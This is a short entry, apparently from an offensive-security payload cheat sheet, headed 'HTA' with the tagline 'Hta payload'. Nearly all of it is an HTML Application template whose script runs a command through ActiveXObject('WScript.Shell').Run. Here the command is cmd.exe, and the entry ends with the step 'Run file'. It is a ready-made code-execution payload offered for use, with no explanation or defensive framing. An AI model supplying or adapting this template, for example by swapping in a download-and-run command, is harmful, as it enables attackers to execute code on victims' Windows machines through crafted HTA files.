---
name: "HTA"
url: ""
tagline: "Hta  payload"
order: 11
added: 2022-10-05
---

**Creating payload:**

```html
<html>
<body>
<script>
	var c= 'cmd.exe'
	new ActiveXObject('WScript.Shell').Run(c);
</script>
</body>
</html>
```

**Execute:** Run file
